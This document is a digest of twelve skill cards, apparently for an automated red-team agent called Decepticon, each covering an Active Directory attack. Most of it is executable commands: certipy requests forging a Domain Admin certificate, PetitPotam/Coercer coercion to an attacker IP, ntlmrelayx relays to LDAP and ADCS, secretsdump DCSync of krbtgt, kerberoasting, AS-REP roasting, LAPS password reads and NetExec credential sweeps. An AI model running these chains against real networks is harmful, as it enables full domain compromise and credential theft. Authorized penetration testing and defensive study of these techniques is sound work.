# Decepticon 战术层 · ad（12 张）

> 蒸馏自 BitterSecurity/Decepticon `skills/` 目录。每节保留触发条件、章节骨架与首条可执行命令。


## ad-certipy-esc-chain
**用途**: ADCS abuse via Certipy — find vulnerable templates (ESC1-ESC15), request a certificate, authenticate as the target, dump the krbtgt. Full chain in 4 commands. Covers ESC1 (any SAN), ESC2 (any-purpose EKU), ESC3 (enrollment-agent), ESC4 (vulnerable ACL), ESC8 (NTLM relay to CA), ESC9/10/11/13.
**触发词**: certipy adcs ad cs esc1 esc2 esc3 esc4 esc6 esc7 esc8 esc9 esc10 esc11 esc13 certificate template enrollment agent ntlm relay
**章节**: 1. Find vulnerable templates | 2. The ESC catalog — quick reference | 3. Exploit ESC1 (the most common) | 4. Authenticate with the cert | 5. DCSync krbtgt (final step) | ESC8 chain (no vulnerable template, but ADCS Web Enrollment is enabled) | ESC9/10 chain (UPN mapping abuse) | OPSEC | References
```bash
certipy find -u 'lowpriv@target.local' -p 'pass' -dc-ip <dc-ip> \
  -enabled -vulnerable -text -stdout
# Output: shows every ESC1-ESC15 finding with the affected template
# Look for: "ESC1", "ESC2", "ESC3" sections in the report
```
```bash
# Request a cert as Domain Administrator
certipy req -u 'lowpriv@target.local' -p 'pass' -dc-ip <dc-ip> \
  -ca 'TARGET-CA' \
  -template 'VulnerableTemplate' \
  -upn 'administrator@target.local' \
  -sid 'S-1-5-21-XXXX-500'
# Output: writes administrator.pfx — full DA cert.
```
<!-- src: standard/ad/certipy-esc-chain/SKILL.md · 5823B -->

## ad-coercer
**用途**: Authentication coercion against Windows / AD — PetitPotam (MS-EFSR), PrinterBug (MS-RPRN), DFSCoerce (MS-DFSNM), ShadowCoerce (MS-FSRVP), Coercer.py meta-tool. Force a Windows machine to NTLM-authenticate to attacker, then relay or crack offline.
**触发词**: petitpotam printerbug dfscoerce shadowcoerce coercer msefsr msrprn msdfsnm msfsrvp authentication coercion ntlm relay
**章节**: The family of coercion vulnerabilities | Workflow | 1. Set up the listener (attacker) | 2. Coerce auth from a target machine | 3. Catch the auth → escalate | Why coerce DC$? — The privilege escalation chain | Targets that work | OPSEC | References
```bash
# Option A: ntlmrelayx (relay auth to a useful service)
sudo impacket-ntlmrelayx -t ldap://dc.target.local --escalate-user lowpriv -smb2support
# OR relay to ADCS for cert-based domain admin:
sudo impacket-ntlmrelayx -t http://ca.target.local/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController
# Option B: just capture the hash
sudo impacket-ntlmrelayx -t ldap://dc.target.local --no-smb-server
# OR with responder
sudo responder -I eth0
```
```bash
# Coercer — meta-tool, tries every vector
git clone https://github.com/p0dalirius/Coercer
sudo python3 Coercer.py coerce -l <attacker_ip> -t <target_ip> -u 'low_priv_user' -p 'pass'
# or anonymous (often works pre-PetitPotam patch):
sudo python3 Coercer.py coerce -l <attacker_ip> -t <target_ip> -u '' -p ''
# Or individual scripts:
python3 PetitPotam.py <attacker_ip> <target_ip>
python3 dfscoerce.py -u lowpriv -p pass <attacker_ip> <target_ip>
python3 printerbug.py target.local/user:pass@<target_ip> <attacker_ip>
```
<!-- src: standard/ad/coercer/SKILL.md · 4704B -->

## ad-ntlm-relay
**用途**: NTLM relay deep-dive — `ntlmrelayx` configuration matrix (SMB, LDAP, LDAPS, HTTP, RPC, IMAP, MSSQL), SMB-signing bypass, target selection (DC for DCSync, ADCS for cert, LAPS reader for cleartext), session relay vs cracking trade-off, multi-relay (forward auth from one victim to many).
**触发词**: ntlm relay ntlmrelayx smb signing ldap ldaps adcs mssql relay multi-relay impacket
**章节**: Target selection matrix | SMB signing — the key constraint | Most useful chains | Coerce → relay to LDAP → RBCD attack | Coerce → relay to ADCS → DA cert | Responder → relay to LDAP for Shadow Credentials | Relay to MSSQL — pivot via xp_cmdshell | Multi-relay — fan-out one auth to many targets | When to crack instead of relay | Signing-required mitigations and bypasses | OPSEC | References
```bash
# Listener
sudo impacket-ntlmrelayx -t ldap://dc.target.local --delegate-access --escalate-user 'lowpriv'
# Now coerce DC$ (see ad-coercer skill)
# ntlmrelayx auto-adds attacker computer to msDS-AllowedToActOnBehalfOfOtherIdentity
# Then S4U2Proxy yourself onto the DC:
impacket-getST -spn 'cifs/dc.target.local' -impersonate Administrator 'target.local/lowpriv:pass'
# → TGS as Administrator for cifs on the DC — full takeover
```
```bash
sudo responder -I eth0 -wd
# Catch broadcast LLMNR / NBT-NS / mDNS
# Then:
sudo impacket-ntlmrelayx -t ldaps://dc.target.local --shadow-credentials --shadow-target victim
# Adds a KeyCredentialLink to 'victim'; then auth as victim via certipy
```
<!-- src: standard/ad/ntlm-relay/SKILL.md · 5229B -->

## ad-operator-specialist-methods
**用途**: Evidence-led ad operator technical methods and evidence interpretation for the relevant environment.
**触发词**: ad_operator investigation methodology technical evidence handoff
**章节**: Directory topology and effective rights | Certificates, delegation and managed secrets
<!-- src: standard/ad/specialist-methods/SKILL.md · 2271B -->

## adcs-esc1
**用途**: Exploit Active Directory Certificate Services ESC1 — vulnerable template allows arbitrary SAN, enabling user impersonation up to domain admin.
**触发词**: adcs esc1 ad certificate services template misconfiguration domain admin
**章节**: 1. Enumerate templates | 2. Identify ESC1 candidates | 3. Request the cert as Domain Admin | 4. Authenticate as Domain Admin | 5. Operate as Domain Admin | 6. Promote | ESC variants quick-ref | OPSEC | CVSS | Defender remediation
```bash
# Certipy (preferred)
certipy find -u USER@DOM -p 'PASS' -dc-ip DC_IP \
  -output /tmp/adcs -text -stdout > /tmp/adcs.txt
# Or check JSON
certipy find -u USER@DOM -p 'PASS' -dc-ip DC_IP -json \
  -output /tmp/adcs.json
```
```
adcs_audit("/tmp/adcs.json")
```
<!-- src: standard/ad/adcs-esc1/SKILL.md · 4591B -->

## asrep-roasting
**用途**: Request AS-REP for accounts with DONT_REQ_PREAUTH set and crack offline — like kerberoast but no auth required.
**触发词**: asrep as-rep roasting kerberos pre-auth dontreqpreauth
**章节**: Prerequisite | 1. Identify vulnerable users | 2. Request AS-REP | 3. Crack offline (hashcat mode 18200) | 4. Userlist sources when zero-auth | 5. Promote | OPSEC | CVSS | Defender fix
```bash
ldapsearch -x -H ldap://DC_IP -D 'USER@DOM' -w 'PASS' \
  -b 'DC=corp,DC=local' \
  '(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' \
  sAMAccountName
```
```bash
# Username list from OSINT, kerbrute validates which exist
kerbrute userenum --dc DC_IP -d DOM users.txt
```
<!-- src: standard/ad/asrep-roasting/SKILL.md · 3659B -->

## bloodhound-bhce
**用途**: BloodHound CE runtime selection and collection analysis for hosted MCP or standalone OSS tools.
**触发词**: bloodhound bhce sharphound zip ingest domain users groups attack paths
<!-- src: standard/ad/bloodhound-bhce/SKILL.md · 1753B -->

## bloodhound-query
**用途**: Analyze authorized AD collection data in BloodHound CE with the active runtime's supported tools and mirrored GUI.
**触发词**: bloodhound collection upload object profile exposure shortest path cypher active directory
**章节**: Hosted engagement | Standalone OSS runtime
<!-- src: standard/ad/bloodhound-query/SKILL.md · 2536B -->

## dcsync
**用途**: Abuse replication rights (DS-Replication-Get-Changes + GetChangesAll) to dump krbtgt and arbitrary user NT hashes from a DC.
**触发词**: dcsync replication rights secretsdump krbtgt nt hash dump
**章节**: 1. Identify DCSync candidates | 2. Execute DCSync | 3. Output files | 4. Highest-value secrets to grab | 5. Golden Ticket (post-DCSync) | 6. Promote | OPSEC | Detection signature (so you know what blue sees) | CVSS | Defender remediation
```
MATCH (n)-[:GetChanges|GetChangesAll]->(:Domain)
RETURN DISTINCT n.name, labels(n)
```
```bash
# All NT hashes including krbtgt
secretsdump.py 'DOM/USER:PASS@DC_IP' -just-dc \
  -outputfile /tmp/secrets
# Just one target user
secretsdump.py 'DOM/USER:PASS@DC_IP' -just-dc-user 'krbtgt'
# With NT hash auth instead of password
secretsdump.py -hashes :NT_HASH 'DOM/USER@DC_IP' -just-dc
# With Kerberos ticket (cleaner OPSEC)
export KRB5CCNAME=/tmp/user.ccache
secretsdump.py -k -no-pass 'DOM/USER@DC_FQDN' -just-dc
```
<!-- src: standard/ad/dcsync/SKILL.md · 4822B -->

## kerberoasting
**用途**: Request Kerberos TGS tickets for SPN-bound service accounts and crack offline with hashcat — classic AD priv-esc primitive.
**触发词**: kerberoasting spn service ticket hashcat
**章节**: Prerequisite | 1. Identify roastable accounts | 2. Request TGS tickets | 3. Crack offline | 4. Promote cracked credential | 5. Post-crack actions | OPSEC notes | CVSS | Common services found
```bash
ldapsearch -x -H ldap://DC_IP -D 'USER@DOM' -w 'PASS' \
  -b 'DC=corp,DC=local' \
  '(&(samAccountType=805306368)(servicePrincipalName=*)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' \
  sAMAccountName servicePrincipalName > /tmp/spns.txt
```
```bash
GetUserSPNs.py DOM/USER:'PASS' -dc-ip DC_IP -request \
  -outputfile /tmp/kerb.hashes
```
<!-- src: standard/ad/kerberoasting/SKILL.md · 3699B -->

## laps
**用途**: Extract LAPS-managed local administrator passwords from AD computer objects (ms-Mcs-AdmPwd / msLAPS-Password).
**触发词**: laps local admin password ldap powerview netexec
**章节**: 1. Detect LAPS deployment | 2. Find delegated readers (your target ACL) | 3. Read passwords (assuming you can) | 4. Bulk-process result | 5. Cracking encrypted LAPS (Windows LAPS only) | 6. Authentication with LAPS pw | OPSEC | CVSS | Defender remediation | Known exemplars
```bash
# Legacy LAPS schema
ldapsearch -x -H ldap://DC_IP -D 'USER@DOM' -w 'PASS' \
  -b 'CN=Schema,CN=Configuration,DC=corp,DC=local' \
  '(name=ms-Mcs-AdmPwd)' name
# Windows LAPS (2023+)
ldapsearch ... '(name=msLAPS-Password)' name
# Either present = LAPS is deployed
```
```
MATCH (n)-[:ReadLAPSPassword]->(c:Computer)
RETURN DISTINCT n.name, c.name
```
<!-- src: standard/ad/laps/SKILL.md · 4617B -->

## netexec
**用途**: NetExec (CrackMapExec successor) — unified SMB/LDAP/MSSQL/WinRM/RDP/SSH/FTP/VNC protocol auth + post-auth modules. 200+ modules incl. BloodHound auto-ingest, ESC1-15 scanning, PrintNightmare, LDAP relay.
**触发词**: netexec nxc cme crackmapexec smb ldap mssql winrm rdp ad spray sweep
**章节**: 1. Install | 2. Protocol auth sweep | 3. Critical modules | 3.1 BloodHound auto-collect (built-in) | 3.2 ADCS ESC1-15 scan | 3.3 Kerberoasting | 3.4 AS-REP roasting | 3.5 Spider SMB shares | 3.6 DC sync (when authorized as DA) | 3.7 Password spray (with lockout protection) | 3.8 Module catalog | 4. Output formats | 5. Decepticon integration | 6. PoC framing
```bash
pipx install netexec      # preferred — isolates deps
# Or:
git clone https://github.com/Pennyw0rth/NetExec && cd NetExec && pipx install .
```
```bash
# Test creds across a subnet — single SMB null bind sweep
nxc smb 10.0.0.0/24
# With creds
nxc smb 10.0.0.0/24 -u alice -p Spring2024!
nxc smb 10.0.0.0/24 -u alice -H aad3b435b51404ee...:31d6cfe0d16ae931...  # NTLM hash
# Across protocols — same creds, different services
nxc ldap   $DC -u alice -p $PW
nxc mssql  10.0.0.5 -u alice -p $PW
nxc winrm  10.0.0.5 -u alice -p $PW
nxc rdp    10.0.0.5 -u alice -p $PW
```
<!-- src: standard/ad/netexec/SKILL.md · 5828B -->